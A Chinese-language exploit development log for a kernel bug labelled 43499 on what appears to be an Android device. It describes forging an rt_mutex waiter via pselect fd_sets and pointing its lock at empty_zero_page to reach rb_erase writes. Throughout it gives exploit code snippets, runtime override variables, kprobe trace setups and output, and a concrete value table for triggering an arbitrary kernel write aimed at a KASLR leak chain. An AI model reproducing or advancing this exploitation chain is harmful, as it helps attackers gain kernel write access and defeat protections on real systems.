# 43499 第三轮：把假 lock 换成「地址已知的内核页」——链已过 trylock，写仍未落地（2026-12-19）

> 承接 [docs/18](18-43499-consumer-chain-death-20261219.md)、[docs/19](19-43499-fake-lock-page-not-ours-20261219.md)。
> 结论先行：**修法方向被验证到 `raw_spin_trylock` 之后**——伪 waiter 的 11 个字全部按设计落位，
> 链确实以我们指定的 lock 地址进入并走过了 trylock；但 `rb_erase` 的两次写入**仍未取得落地证据**，
> 本轮新增两个运行期开关与一套「按 lock 地址过滤」的探针方法，把下一步压到一次实验。

## 1. 这一轮要解决的问题

docs/19 的结论是：假 lock 页从来不是我们的 payload（撞上活 `futex_pi_state` 就 `-EDEADLK` 安全返回，
撞上被回收的用户页就在 `rb_leftmost` 解引用处 panic）。于是提出修法：

> 不再依赖 skb reclaim / KernelSnitch，**直接把 `waiter->lock` 盖成一个地址已知、内容可控的内核页**。

本轮就是执行这条修法，并回答一个问题：**链能不能走到 `rb_erase` 并真的写出去？**

## 2. 方法：三个不需要重编的抓手

### 2.1 `SLIDE_POISON_LOCK`（上一轮已存在，本轮首次真正生效）

`exploit/src/slide.c::prepare_slide_pselect_fdsets()` 里盖章时读环境变量：

```c
uint64_t lock_word = (uint64_t)fake_lock;
const char *pe = getenv("SLIDE_POISON_LOCK");
if (pe && *pe) { uint64_t v = strtoull(pe, NULL, 0); if (v) lock_word = v; }
```

即伪 waiter 的 `lock` 字段（word7）可以整字替换，**无需重编、无需 KernelSnitch**。
同时该模式会跳过页准备（`poison-lock mode ... (skip KernelSnitch)`），一轮只做链走。

### 2.2 本轮新增：`SLIDE_WORD0..SLIDE_WORD10`（逐字覆盖伪 waiter）

伪 waiter 的每个字段都可以用 `<hex>` 单独覆盖，便于做「无害配置」实验：

```
SLIDE_WORD0=<tree_entry.rb_parent_color>   # rb_erase 的 parent
SLIDE_WORD1=<tree_entry.rb_right>          # Case1/2 的 child
SLIDE_WORD2=<tree_entry.rb_left>           # Case2 的 tmp（写值来源）
...
SLIDE_WORD10=<ww_ctx>
```

### 2.3 本轮新增：`SLIDE_ATTEMPTS=<n>`（限制尝试轮数）

调试时用 `SLIDE_ATTEMPTS=1`：只盖一次章、只走一次链。原因见 §5——重复 attempt 会在
**同一个假 lock 页**里累积 `rt_mutex` 树状态（`rb_root`/`rb_leftmost` 指向上一轮的内核栈 waiter，
而那块栈可能已释放），这是不确定性的主要来源。

### 2.4 探针：按 lock 地址过滤（本轮的关键工程改进）

tracefs kprobe 支持给事件写 `filter`，于是可以把「只属于这次链走的事件」留下来：

```
p:b0 rt_mutex_adjust_prio_chain task=%x0 next=%x3 top=%x5      filter: next == <LOCK>
p:b2 ...+0x98  lock=%x8                                        filter: lock == <LOCK>
p:b3 ...+0xe4  lock=+0x38(%x25):x64 wprio=+0x44(%x25):u32 tprio=+0x84(%x19):u32
p:b5 ...+0xf8  lock=%x24 res=%x0 q0=+0(%x24):x64 q2=+0x10(%x24):x64 q3=+0x18(%x24):x64
p:b6 ...+0x130 lb=%x27 lock=%x24
p:b7 ...+0x144 pc=%x8 waiter=%x25 lock=%x24
p:b8 ...+0x168 node=%x0 root=%x1 lock=%x24
p:b9 ...+0x184 lock=%x24
p:bC ...+0x184 lock=%x24 bid=@random_table+0x108:x64 lgr=@loggers+8:x64
```

（`@symbol+off` 可以直接读内核数据；`random_table+0x108` 就是 `random_table[4].data`，
即 `&sysctl_bootid` 那个槽——bC 用来确认写落点。）

**踩过的坑**：判「探针是否注册成功」不能用 `grep "/$name:"`（`kprobe_events` 里是
`p:kprobes/name `，没有冒号），否则 filter 全部没写进去，trace 会被无关事件淹没。
本轮的固定写法是 `[ -d events/kprobes/$name ]`，并把 `cat events/kprobes/$name/filter`
回读进就绪文件，另加 `SELFTEST_B0=<count>` 现场自检。

## 3. 实测结果 A：印章（盖章）完全正确

`adjtip` 探针直接读 `task->pi_blocked_on` 指向的 11 个字，本轮拿到的最干净一条：

```
timeout-11018 [001] d..1. 125.076672: adjtip task=0xffffff8972ca12c0 tprio=121 blocked=0xffffffc051c39ca8
  w0=0xffffff802a092998   # tree_entry.rb_parent_color = P0_ALIAS(loggers[0][1])   ✔
  w1=0x0                  # rb_right                                            ✔
  w2=0xffffff802a4d4758   # rb_left  = P0_ALIAS(&random_table[4].data)          ✔
  w3=0xffffff802a092998   # pi_tree_entry.rb_parent_color                       ✔
  w6=0xffffff802a09ee00   # task = P0_ALIAS(init_task)                          ✔
  w7=0xffffff89fdb83350   # lock = 注入值                                       ✔
  w8=0x8200000000         # wake_state=0 + prio=130                             ✔
```

**结论：pselect 盖章落点、字序、别名换算三者都对。** 这一条同时把「shift=13 + res 位图承载深部字」
的几何彻底钉死（20 轮 attempt 里 20 次都是这套值）。

## 4. 实测结果 B：链以我们指定的 lock 进入，并走过了 trylock

同一轮里链入口探针（`rt_mutex_adjust_prio_chain+0x0`）：

```
timeout-11018 [001] d..1. 125.076700: st0 task=0xffffff8972ca12c0 chwalk=0x0 orgl=0x0
  next=0xffffff89fdb83350 top=0xffffff8972ca12c0
```

`next_lock` 就是注入值、`orig_lock=0`、`top_task=task` ⇒ 进入链时所有前置判据都过。

再往后一条**间接但很硬**的证据：`+0xf8`（`raw_spin_trylock` 之后那条 `cbnz w0`）这个探针，
在整轮实验里已经触发过 **16009 次**（全是系统里别人的 rt_mutex 链），而在本次事件之后
**再也没有任何一次**：

```
grep "stv:" tp13.log | tail -1   ->  ... 125.005196: stv ... q0=0x1 ...
（本次链走 125.0767 之后到实验结束 187.9s，stv 计数恒为 0）
```

traceprobe 在 fetcharg 取数失败时会**单独禁用该探针**。也就是说：
链**确实执行到了 `+0xf8`**（否则探针不会被这次事件干掉），只是在取 `lock` 页内容时失败了。
结合 `+0xf0 → +0xf4 (bl raw_spin_trylock) → +0xf8` 的顺序，说明
**`raw_spin_trylock(&lock->wait_lock)` 已经执行**——按源码它就该在这里进入 `rt_mutex_adjust_prio_chain`
的「拿到锁」分支（`lock != orig_lock` → owner 判定 → dequeue → `rb_erase` → enqueue）。

## 5. 实测结果 C：pagemap 换算不可信，不能用它拿「地址已知的页」

按 `target.h`：`kaddr = 0xffffff8000000000 + (pfn*4096) - 0x80000000`。
root 侧读 `/proc/self/pagemap` 取 PFN，实测（同一台机器、多次重启）：

| 轮次 | 页类型 | raw entry | pfn | 换算出的 phys | 判断 |
|---|---|---|---|---|---|
| kp14 | page-cache（/data 文件） | `0xa100000000a5e7dd` | `0xa5e7dd` | ≈41.5 GB | **超出 MemTotal（11.5 GB）** |
| kp15 | 匿名页（mlock） | `0x81000000000eb82f` | `0xeb82f` | ≈3.9 GB | 合理 |
| kp16 | 匿名页（mlock） | `0x8100000000092a144` | `0x92a144` | ≈41 GB | **超出 MemTotal** |

即同一设备上 pagemap 给出的 PFN 是**双峰**的（约 3.7–4 GB 与约 40–43 GB 两簇），
后一簇不可能是 RAM。无论成因（厂商补丁 / 大页 folio / 高位内存描述），结论是硬的：
**不能用 pagemap 当「已知地址内核页」的来源**。

顺带排掉一个误判方向：`pselect_ret` 从 196 变成 189 并不是盖章错位，而是注入的 lock 值
popcount 变化（`0xffffff89fdb83350` 有 44 位，`0xffffff806b830350` 有 37 位，差正好 7），
说明 res 位图承载路径本身是稳定的。

## 6. 实测结果 D：换成 kallsyms 的 `empty_zero_page` 后，机器重启了

用 `empty_zero_page`（`B` 段，绝对有效、全零、可写，地址来自 `/proc/kallsyms`）当假 lock：

* 探针全部注册成功、filter 全部生效（`KEN=1 TON=1`）；
* 链走开始后约 90 s**整机重启**（uptime 归零，`r19.out` 尾部被 NUL 填充，trace 只留到崩溃前
  0.3 s，`tp16.log` 里没有 kprobe 事件——崩溃前未落盘的 trace 全丢）。

对照：同一套探针 + 一个 40 GB 的「假地址」lock 跑了整整 20 轮 attempt，**毫无反应**
（无写入、无重启、`boot_id` 恒定）。

也就是说：**只有当地址真的可访问时，链才会继续到会写东西的那几步**。这与 §4 的
`+0xf8` 证据互相印证。至于重启的直接原因，最可能是**同一页里累积的 rt_mutex 树状态**：
第 2 轮 `rt_mutex_enqueue` 会顺着上一轮留下的 `rb_root` 走（那是上一轮 waiter 的内核栈地址，
而那块栈在子进程退出后已回收），`rb_insert_color_cached` 的旋转会往已释放栈上写。
这正是 §2.3 那个 `SLIDE_ATTEMPTS=1` 开关存在的原因。

（本轮仍无 pstore/oops 通道——docs/17 已说明；崩溃类结论只能靠「重启 + 现场日志」推断。）

## 7. 已知但未在本轮做完的一步（下机即用，一行命令）

把「会写坏东西」的两次写**故意改成无害落点**，就能在拿到写原语直接证据的同时不破坏系统：

| 字段 | 值 | 含义 |
|---|---|---|
| `SLIDE_POISON_LOCK` | `empty_zero_page + 0x1350` | 假 lock 结构落在一个绝对有效的零页里 |
| `SLIDE_WORD0` | `empty_zero_page + 0x800` | `rb_erase` 的 `parent` 指向同页空白处 |
| `SLIDE_WORD1` | `0` | `child = NULL` |
| `SLIDE_WORD2` | `P0_ALIAS(&random_table[4].data)` | Case2 的 `tmp` |
| `SLIDE_ATTEMPTS` | `1` | 只走一次链 |

按源码，这条配置会执行 `rb_erase` 的 Case 2：

```c
/* lib/rbtree.c: __rb_erase_augmented() */
parent = rb_parent(node);          /* = word0 = 零页+0x800 */
tmp->__rb_parent_color = pc;       /* 写 *(&random_table[4].data) = 零页+0x800 */
__rb_change_child(node, tmp, parent, root);  /* 写 *(零页+0x808) */
```

预期可观测结果：`/proc/sys/kernel/random/boot_id` 的输出**立刻变成**
`(&random_table[4].data, 0)` 那 16 个字节（`proc_do_uuid` 直接 `sprintf("%pU", table->data)`），
即一个可读、可对照、且不破坏任何真实对象的内核任意地址写。

bC 探针（`bid=@random_table+0x108`）会同步显示该槽从 `&sysctl_bootid` 变成我们写的值。

本轮因为设备要交回给人工、且上一轮已触发一次重启，这一步留作下一轮第一条命令。

## 8. 本轮判据小结

| 判据 | 状态 |
|---|---|
| 伪 waiter 11 字盖章 | **实测正确**（kp13，逐字对照） |
| 链以注入 lock 进入（`next_lock`） | **实测正确**（st0，`chwalk=0 orgl=0`） |
| 链走过 `raw_spin_trylock` | **实测间接证明**（`+0xf8` 探针在本次事件后被单点禁用） |
| 访问不存在的 lock 地址时链停住 | **实测**（40 GB 假地址跑满 20 轮无任何反应） |
| `rb_erase` 两次写落地 | **尚未取得**（`boot_id` 槽前后一致；bC 待跑） |
| pagemap 取已知页 | **判死**（PFN 双峰、部分落在 40 GB+） |
| skb reclaim / KernelSnitch 依赖 | **已绕开**（poison-lock 模式不再需要） |

## 9. 复现所需现场（均在 `/data/local/tmp`，本轮新增）

* `kp16_setup.sh <LOCK>`：11 个按 lock 过滤的探针 + filter 回读 + `SELFTEST`，`trace_pipe` 落盘
* `kp18_run.sh`：一条龙脚本（取 `empty_zero_page` → 算 lock/w0 → 起探针 → `SLIDE_ATTEMPTS=1` 跑一轮
  → 前后各读一次 `boot_id` → 落 `r20.out`）
* `flk_helper.c`：pagemap 换算 + 页监控（**结论：仅作诊断，不可用于取地址**）；`kbase` 模式只做 64 位加法
* `kp13_ana2.sh` / `kp13_ana3.sh` / `kp15_ana.sh`：trace 取证与「探针是否被禁用」的判定脚本

## 10. 下一步（按优先级）

1. 跑 §7 的无害配置，拿 `boot_id` 前后对照 —— **这是写原语落地的直接证据**；
2. 若 Case 2 成立，再把 `SLIDE_WORD0` 换成真实目标（`P0_ALIAS(&loggers[0][1])`），
   把「写哪里」从零页换回真实槽位，验证 docs/19 里的 leak 逻辑；
3. 用 `SLIDE_ATTEMPTS>1` 复现重启，确认「同页树状态累积」是否为唯一原因；
4. 只有在 1–3 都成立后，才把 `boot_id` 泄漏接回 KASLR 链（docs/18 的 `slide_read_stext()`）。
